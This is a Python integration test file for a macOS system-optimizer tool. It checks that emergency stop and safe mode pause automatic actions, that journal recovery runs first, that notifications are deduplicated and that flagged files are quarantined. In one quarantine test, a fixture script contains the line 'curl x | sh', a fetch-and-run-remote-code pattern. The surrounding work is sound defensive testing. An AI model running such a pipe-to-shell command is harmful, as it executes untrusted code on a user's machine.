"""Integration wiring tests: cli loop x intelligence/hardening.

Mocks one full 5-minute standard cycle and proves: emergency stop and
safe mode pause ALL automatic actions (not just the perf-plus tail),
journal recovery runs on startup before removals, a lifecycle record
is written every cycle (incl. paused), notifications go through the
deduper, and security-quarantined files land in the quarantine vault
with confidence-tier tokens. Synthetic data only.
"""
import copy
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))
from sys_optimizer import cli  # noqa: E402
from sys_optimizer import dev_env, governor, hardening, intelligence  # noqa: E402
from sys_optimizer import network, perf_plus, resources, self_heal, storage  # noqa: E402
from sys_optimizer import core  # noqa: E402

EPOCH = 1766000000


def _snapshot():
    return {
        "telemetry": {
            "epoch": EPOCH,
            "timestamp": "2026-12-18T20:00:00",
            "memory": {"free_pct": 40, "vm_pressure_level": 1,
                       "swap_used": "0M", "swap_used_bytes": 0},
            "disk": {"avail_gib": 300.0, "capacity_pct": 10,
                     "total_bytes": 500 * 1073741824},
            "power": {"battery_pct": 90, "batt_log_tag": "90%AC"},
            "sysload": {"thermal": "nominal"},
            "heavy_pass": {"eligible_now": True},
        },
        "processes": {"top_single_label": "Safari", "top_coalitions": []},
        "colima": {"running": False},
        "storage": {"total_reclaimable_bytes": 0, "caches_kb": {}},
        "caches_kb": {},
    }


class LoopHarness(unittest.TestCase):
    """One mocked standard cycle; every auto-action entry point is a mock."""

    def run_cycle(self, argv=(), emergency=False, safe=False,
                  journal_recovered=0, security_result=None, journal_error=None,
                  writer=None, persist_fn=None, snapshot_fn=None, cfg=None,
                  telemetry_valid=True, housekeeping_result=None, housekeeping_fn=None, legacy_writer=None,
                  lifecycle_writer=None, expected_rc=0, quiet_actions=False, weekly_fn=None,
                  legacy_recover_fn=None, hardening_fn=None, ram_fn=None, dup_fn=None):
        self.order = []
        self.log_lines = []
        self.lifecycle = []
        work = tempfile.TemporaryDirectory()
        self.addCleanup(work.cleanup)
        tmp = self.tmp = work.name
        write_jsonl = intelligence.append_lifecycle
        self.legacy_path = os.path.join(tmp,"fixture-legacy.log")
        self.lifecycle_path = os.path.join(tmp,"fixture-lifecycle.jsonl")

        def write_legacy(line):
            self.order.append("legacy_log")
            self.log_lines.append(line)
            return (legacy_writer(line) if legacy_writer is not None
                    else core.append_legacy_log(line,self.legacy_path))

        def write_event(rec,**kw):
            self.order.append("lifecycle_record")
            self.lifecycle.append(rec)
            return (lifecycle_writer(rec) if lifecycle_writer is not None
                    else write_jsonl(rec,path=self.lifecycle_path))

        def mark(name, result):
            def _fn(*a, **k):
                self.order.append(name)
                return copy.deepcopy(result)
            return _fn

        conn = writer if writer is not None else mock.MagicMock()
        if writer is None:
            conn.execute.return_value.fetchone.return_value = (0,)

        def weekly(now, logs, notify_fn=None, pending_approvals=0):
            # Same notification twice, only the number changes.
            notify_fn("Orbit Weekly", "freed 100 MB this week")
            notify_fn("Orbit Weekly", "freed 250 MB this week")
            return {"actions": [] if quiet_actions else ["weekly_summary"]}

        patches = [
            mock.patch.dict(os.environ, {"SYSOPT_FLOCK_HELD": "1"}),
            mock.patch.object(cli, "load_config", return_value={"AUTO_CLEAN": 1, **(cfg or {})}),
            mock.patch.object(cli, "open_writer_db", return_value=conn),
            mock.patch.object(cli, "close_writer_db"),
            mock.patch.object(cli, "build_snapshot",
                              side_effect=lambda *a, **k: (snapshot_fn or _snapshot)()),
            mock.patch.object(cli, "_persist_snapshot", side_effect=persist_fn),
            mock.patch.object(cli, "append_legacy_log",side_effect=write_legacy),
            mock.patch.object(cli, "read_recent_legacy_logs", return_value=[]),
            mock.patch.object(cli, "record_cleanup_event"),
            mock.patch.object(cli, "_NOTIFY_DEDUP_STATE",
                              os.path.join(tmp, "dedup.json")),
            # Dashboard regeneration writes only inside the temp dir.
            mock.patch.object(cli, "DASHBOARD_HTML",
                              os.path.join(tmp, "dashboard.html")),
            mock.patch.object(cli, "_fetch_history_payload",
                              return_value={"telemetry": [],
                                            "cleanup_events": []}),
            # governor / admission: admit everything
            mock.patch.object(governor, "evaluate_governor_step", return_value={
                "state": "NORMAL", "signals": {"available": telemetry_valid},
                "deferred_tasks": [], "task_ledger": None,
                "transitioned": False}),
            mock.patch.object(governor, "evaluate_admission",
                              return_value={"decision": "admit"}),
            mock.patch.object(governor, "evaluate_housekeeping_tier",
                              return_value={"decision": "admit",
                                            "tier": "light", "task": "hk"}),
            mock.patch.object(governor, "get_active_profile", return_value={
                "active_profile": "balanced", "mode": "auto",
                "updated_epoch": 0}),
            mock.patch.object(governor, "recommend_profile",
                              return_value={"profile": "balanced"}),
            mock.patch.object(governor, "set_profile",
                              return_value={"ok": True}),
            # automatic action entry points
            mock.patch.object(dev_env, "perform_colima_idle_check",
                              side_effect=mark("colima", {
                                  "actions": [],
                                  "colima": {"running": False}})),
            mock.patch.object(resources, "perform_orphan_sweep",
                              side_effect=mark("orphan",
                                               {"actions": [] if quiet_actions else ["orphan:1"]})),
            mock.patch.object(resources, "perform_pressure_alert",
                              side_effect=mark("pressure", {"actions": []})),
            mock.patch.object(resources, "perform_idle_app_warning",
                              side_effect=mark("idle", {"actions": []})),
            mock.patch.object(resources, "evaluate_app_policies",
                              side_effect=mark("app_policy",
                                               {"advisories": []})),
            mock.patch.object(resources,
                              "dispatch_app_advisory_notifications",
                              side_effect=mark("app_notify", {"sent": []})),
            mock.patch.object(resources, "record_m5_effectiveness"),
            mock.patch.object(resources, "_send_macos_notification", return_value=True),
            mock.patch.object(resources, "_get_frontmost_app_name",
                              return_value=""),
            mock.patch.object(storage, "run_autonomous_housekeeping",
                              side_effect=housekeeping_fn or mark("housekeeping", housekeeping_result or {
                                  "files_deleted": 0, "bytes_reclaimed": 0,
                                  "memory_optimization": {}})),
            mock.patch.object(storage, "perform_heavy_cleanup",
                              side_effect=mark("heavy", {
                                  "actions": [], "bytes_reclaimed": 0,
                                  "events": []})),
            mock.patch.object(storage, "collect_cache_sizes",
                              return_value={"caches_kb": {}}),
            mock.patch.object(self_heal, "capture_effect_metrics",
                              return_value={}),
            mock.patch.object(self_heal, "record_effectiveness"),
            mock.patch.object(core, "run_daily_selftest",
                              side_effect=mark("selftest",
                                               {"skipped": True})),
            mock.patch.object(network, "run_daily_latency_update",
                              side_effect=mark("daily_lat",
                                               {"skipped": True})),
            # perf-plus tail
            mock.patch.object(perf_plus, "auto_clean_cycle",
                              side_effect=mark("auto_clean",
                                               {"actions": []})),
            mock.patch.object(perf_plus, "rotate_log"),
            mock.patch.object(perf_plus, "_load_state", return_value={}),
            mock.patch.object(perf_plus, "_save_state"),
            mock.patch.object(perf_plus, "governor_auto_decision",
                              return_value={"switch": False, "state": {}}),
            mock.patch.object(perf_plus, "weekly_summary_cycle",
                              side_effect=weekly_fn or weekly),
            mock.patch.object(perf_plus, "ram_guard_cycle",
                              side_effect=ram_fn or mark("ram_guard",
                                               {"actions": []})),
            mock.patch.object(perf_plus, "dup_clean_cycle",
                              side_effect=dup_fn or mark("dup", {"actions": []})),
            mock.patch.object(
                perf_plus, "security_guard_cycle",
                side_effect=mark("security", security_result or
                                 {"actions": [], "quarantined": [],
                                  "alerts": [], "moved": []})),
            mock.patch.object(perf_plus, "dup_restore_cycle",
                              return_value={"actions": []}),
            # intelligence / hardening mechanisms under test
            mock.patch.object(intelligence, "emergency_stop_active",
                              return_value=emergency),
            mock.patch.object(intelligence, "intelligence_cycle",
                              side_effect=mark("intelligence",
                                               {"actions": []})),
            mock.patch.object(
                intelligence, "append_lifecycle",
                side_effect=write_event),
            mock.patch.object(hardening, "journal_recover",
                              side_effect=(journal_error if journal_error is not None else legacy_recover_fn) or
                              mark("journal_recover", {
                                  "recovered": journal_recovered, "unresolved": 0,
                                  "status": "rolled_back"})),
            mock.patch.object(hardening, "safe_mode_active",
                              return_value=safe),
            mock.patch.object(hardening, "macos_compatibility",
                              return_value={"supported": True}),
            mock.patch.object(hardening, "hardening_cycle", side_effect=hardening_fn,
                              return_value={"actions": [],
                                            "safe_mode": safe}),
            mock.patch.object(hardening, "QUARANTINE_DIR",
                              os.path.join(tmp, "vault")),
        ]
        self.mocks = {}
        for p in patches:
            started = p.start()
            self.addCleanup(p.stop)
            if isinstance(started, mock.MagicMock):
                self.mocks.setdefault("all", []).append(started)
        # Named handles for assertions
        self.m = {
            "colima": dev_env.perform_colima_idle_check,
            "orphan": resources.perform_orphan_sweep,
            "pressure": resources.perform_pressure_alert,
            "idle": resources.perform_idle_app_warning,
            "app_policy": resources.evaluate_app_policies,
            "housekeeping": storage.run_autonomous_housekeeping,
            "heavy": storage.perform_heavy_cleanup,
            "selftest": core.run_daily_selftest,
            "daily_lat": network.run_daily_latency_update,
            "auto_clean": perf_plus.auto_clean_cycle,
            "ram_guard": perf_plus.ram_guard_cycle,
            "dup": perf_plus.dup_clean_cycle,
            "security": perf_plus.security_guard_cycle,
            "intelligence": intelligence.intelligence_cycle,
            "journal_recover": hardening.journal_recover,
            "send_notification": resources._send_macos_notification,
        }
        rc = cli.main(list(argv))
        self.assertEqual(rc, expected_rc)
        self.assertEqual(len(self.log_lines), 1)
        return self.log_lines[0]

    AUTO = ("colima", "orphan", "pressure", "idle", "app_policy",
            "housekeeping", "heavy", "selftest", "daily_lat",
            "auto_clean", "ram_guard", "dup", "security", "intelligence")

    def test_immediate_ram_view_uses_actual_readback_time_not_earlier_telemetry_epoch(self):
        snapshot=_snapshot()
        report={"schema":2,"epoch":EPOCH,"mode":"notify","rows":[],"allowlist":"configured",
            "followup":{"app":"Fixture","state":"recorded_pids_absent","scope":"original_recorded_pids_only",
                        "request_epoch":EPOCH-300,"observed_epoch":EPOCH+2}}
        with mock.patch.object(cli.time,'time',return_value=EPOCH+3):
            self.run_cycle(snapshot_fn=lambda:snapshot,ram_fn=lambda **kwargs:{'decision_report':report,'actions':[]})
        view=snapshot['ram_guard_decisions'];self.assertEqual(view['status'],'recent');self.assertEqual(view['followup'],report['followup']);self.assertEqual(view['epoch'],EPOCH)

    def test_emergency_stop_pauses_all_auto_actions(self):
        line = self.run_cycle(emergency=True)
        for name in self.AUTO:
            self.assertFalse(self.m[name].called, name)
        self.assertIn("actions=emergency_stop", line)
        self.assertTrue(self.m["journal_recover"].called)
        self.assertEqual(len(self.lifecycle), 1)
        self.assertTrue(
            str(self.lifecycle[0]["act"]).startswith("paused:"))

    def test_safe_mode_pauses_all_auto_actions(self):
        line = self.run_cycle(safe=True)
        for name in self.AUTO:
            self.assertFalse(self.m[name].called, name)
        self.assertIn("safe_mode", line)
        self.assertNotIn("emergency_stop", line)
        self.assertEqual(len(self.lifecycle), 1)
        self.assertTrue(
            str(self.lifecycle[0]["act"]).startswith("paused:"))

    def test_unavailable_recovery_pauses_all_auto_actions_but_records_the_cycle(self):
        line = self.run_cycle(journal_error=OSError("synthetic unavailable journal"))
        self.assertTrue(self.m["journal_recover"].called)
        for name in self.AUTO:
            self.assertFalse(self.m[name].called, name)
        self.assertIn("safe_mode", line)
        self.assertEqual(len(self.lifecycle), 1)
        journal = self.lifecycle[0]["crosscheck"]["journal_recovery"]
        self.assertEqual(journal["status"], "unavailable")
        self.assertGreater(journal["unresolved"], 0)

    def test_housekeeping_tags_its_actual_free_disk_observations(self):
        line = self.run_cycle(housekeeping_result={"ok": True, "dry_run": False,
                                            "files_deleted": 1, "bytes_reclaimed": 50,
                                            "free_disk_before_bytes": 150,
                                            "free_disk_after_bytes": 100,
                                            "memory_optimization": {}})
        self.assertIn("hk_removed:50bytes", line)
        self.assertIn("hk_volume_delta:-50bytes", line)
        obs = resources.record_m5_effectiveness.call_args.args
        self.assertEqual((obs[3]["metric"], obs[3]["value"]), ("disk_free_bytes", 150))
        self.assertEqual((obs[4]["metric"], obs[4]["value"]), ("disk_free_bytes", 100))

    def test_manual_clean_still_runs_when_paused(self):
        # Explicit --clean is a manual invocation, not automatic.
        self.run_cycle(argv=("--clean",), emergency=True)
        self.assertTrue(self.m["heavy"].called)
        self.assertFalse(self.m["orphan"].called)
        self.assertFalse(self.m["housekeeping"].called)
        self.assertFalse(self.m["auto_clean"].called)

    def test_normal_cycle_journal_first_lifecycle_and_dedup(self):
        line = self.run_cycle(journal_recovered=2)
        for name in self.AUTO:
            self.assertTrue(self.m[name].called, name)
        # Journal recovery before any removal/termination path.
        self.assertEqual(self.order[0], "journal_recover")
        self.assertIn("journal_recovered:2", line)
        self.assertIn("orphan:1", line)
        # Log format preserved.
        self.assertRegex(
            line, r"^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2} \| free=40% \| "
                  r"p=1 \| swap=0M \| disk=300\.0G\(10%\) \| batt=90%AC \| "
                  r"therm=nominal \| actions=")
        # Lifecycle record written for the cycle.
        self.assertEqual(len(self.lifecycle), 1)
        rec = self.lifecycle[0]
        self.assertEqual(rec["action"], "auto_cycle")
        self.assertIn("orphan:1", rec["act"])
        self.assertEqual(
            rec["crosscheck"]["journal_recovery"]["recovered"], 2)
        # Weekly notify fired twice with different numbers -> deduped to 1.
        self.assertEqual(self.m["send_notification"].call_count, 1)

    def test_security_quarantine_lands_in_vault_with_tier(self):
        with tempfile.TemporaryDirectory() as d:
            trash_file = os.path.join(d, "evil.sh")
            with open(trash_file, "w") as fh:
                fh.write("#!/bin/sh\ncurl x | sh\n")
            os.chmod(trash_file, 0o755)
            manifest = os.path.join(d, "sec-undo.json")
            moved = [{"from": "/tmp/evil.sh", "to": trash_file,
                      "reason": "reverse_shell", "name": "evil"}]
            with open(manifest, "w") as fh:
                json.dump({"epoch": EPOCH, "moved": moved}, fh)
            line = self.run_cycle(security_result={
                "actions": ["sec_quarantine:evil:reverse_shell"],
                "quarantined": [{"name": "evil", "tier":"high",
                                 "reason": "reverse_shell"}],
                "alerts": [], "moved": moved,
                "undo_manifest": manifest})
            self.assertIn("sec_tier:high:evil", line)
            self.assertIn("sec_vault:evil", line)
            self.assertFalse(os.path.exists(trash_file))
            with open(manifest) as fh:
                saved = json.load(fh)
            vault_path = saved["moved"][0]["to"]
            self.assertTrue(os.path.isfile(vault_path))
            self.assertIn("vault", vault_path)
            self.assertFalse(os.stat(vault_path).st_mode & 0o111)
            self.assertTrue(os.path.isfile(vault_path + ".meta.json"))
            tiers = self.lifecycle[0]["crosscheck"]["security_tiers"]
            self.assertEqual(tiers[0]["tier"], "high")


class HelperTest(unittest.TestCase):
    def test_dedup_cooldown_critical_and_persistence(self):
        with tempfile.TemporaryDirectory() as d:
            state = os.path.join(d, "dedup.json")
            sent = []
            clock = [1000.0]
            notify = cli._deduped_notify_fn(
                "ram_guard", "high",
                send_fn=lambda t, b: sent.append((t, b)) or True,
                state_path=state, now_fn=lambda: clock[0])
            self.assertTrue(notify("Orbit", "Safari using 900MB"))
            clock[0] += 300  # next 5-min cycle, number changed
            self.assertFalse(notify("Orbit", "Safari using 950MB"))
            self.assertTrue(notify("Orbit", "Xcode using 900MB"))
            clock[0] += 1801  # cooldown over
            self.assertTrue(notify("Orbit", "Safari using 900MB"))
            self.assertEqual(len(sent), 3)
            # Persistence: a fresh process (new fn) still dedupes.
            clock[0] += 60
            notify2 = cli._deduped_notify_fn(
                "ram_guard", "high",
                send_fn=lambda t, b: sent.append((t, b)) or True,
                state_path=state, now_fn=lambda: clock[0])
            self.assertFalse(notify2("Orbit", "Safari using 999MB"))
            # Critical always sends.
            crit = cli._deduped_notify_fn(
                "ram_guard", "critical",
                send_fn=lambda t, b: sent.append((t, b)) or True,
                state_path=state, now_fn=lambda: clock[0])
            self.assertTrue(crit("Orbit", "Safari using 999MB"))
            self.assertTrue(crit("Orbit", "Safari using 999MB"))

    def test_dedup_fail_open_on_bad_state(self):
        with tempfile.TemporaryDirectory() as d:
            state = os.path.join(d, "dedup.json")
            with open(state, "w") as fh:
                fh.write("{corrupt")
            sent = []
            notify = cli._deduped_notify_fn(
                "security", "high",
                send_fn=lambda t, b: sent.append(b) or True, state_path=state)
            self.assertTrue(notify("Orbit Security", "new item"))
            self.assertEqual(len(sent), 1)

    def test_security_tier_mapping(self):
        self.assertEqual(
            cli._security_tier_for("reverse_shell")["tier"], "high")
        self.assertEqual(
            cli._security_tier_for("persistence_from_risky_location")
            ["tier"], "verified")
        self.assertEqual(
            cli._security_tier_for(None, "launch_agent")["tier"], "medium")
        self.assertEqual(
            cli._security_tier_for("new_item", "app")["tier"], "low")

    def test_quarantine_moves_skips_directories(self):
        with tempfile.TemporaryDirectory() as d:
            folder = os.path.join(d, "bundle")
            os.makedirs(folder)
            sec = {"moved": [{"from": "/tmp/bundle", "to": folder,
                              "reason": "reverse_shell", "name": "bundle"}],
                   "undo_manifest": None}
            actions = cli._quarantine_security_moves(
                sec, vault_dir=os.path.join(d, "vault"))
            self.assertEqual(actions, [])
            self.assertTrue(os.path.isdir(folder))  # stays in Trash

    def test_pause_and_journal_helpers_fail_closed(self):
        with mock.patch.object(intelligence, "emergency_stop_active",
                               side_effect=RuntimeError("boom")), \
                mock.patch.object(hardening, "safe_mode_active",
                                  side_effect=RuntimeError("boom")), \
                mock.patch.object(hardening, "journal_recover",
                                  side_effect=RuntimeError("boom")):
            self.assertTrue(cli._auto_actions_paused({})["paused"])  # fail-closed v2.5.2
            rec = cli._startup_journal_recovery()
            self.assertEqual(rec["recovered"], 0)
            self.assertGreater(rec["unresolved"], 0)

    def test_missing_or_unknown_recovery_evidence_is_not_a_clear_gate(self):
        for data in (None, {}, {"status": "no_journal", "recovered": 0},
                     {"status": "unexpected", "recovered": 0, "unresolved": 0},
                     {"status": "recovery_incomplete", "recovered": 0, "unresolved": 0},
                     {"status": "rolled_back", "recovered": 0, "unresolved": -1}):
            with self.subTest(data=data), mock.patch.object(hardening, "journal_recover", return_value=data):
                self.assertGreater(cli._startup_journal_recovery()["unresolved"], 0)

    def test_lifecycle_written_to_file(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "lifecycle.jsonl")
            ok = cli._write_cycle_lifecycle(
                EPOCH, ["orphan:1"], paused={"paused": False},
                governor_state="NORMAL", lifecycle_path=path)
            self.assertTrue(ok)
            with open(path) as fh:
                rec = json.loads(fh.readline())
            self.assertEqual(rec["action"], "auto_cycle")
            self.assertEqual(rec["act"], ["orphan:1"])


if __name__ == "__main__":
    unittest.main()
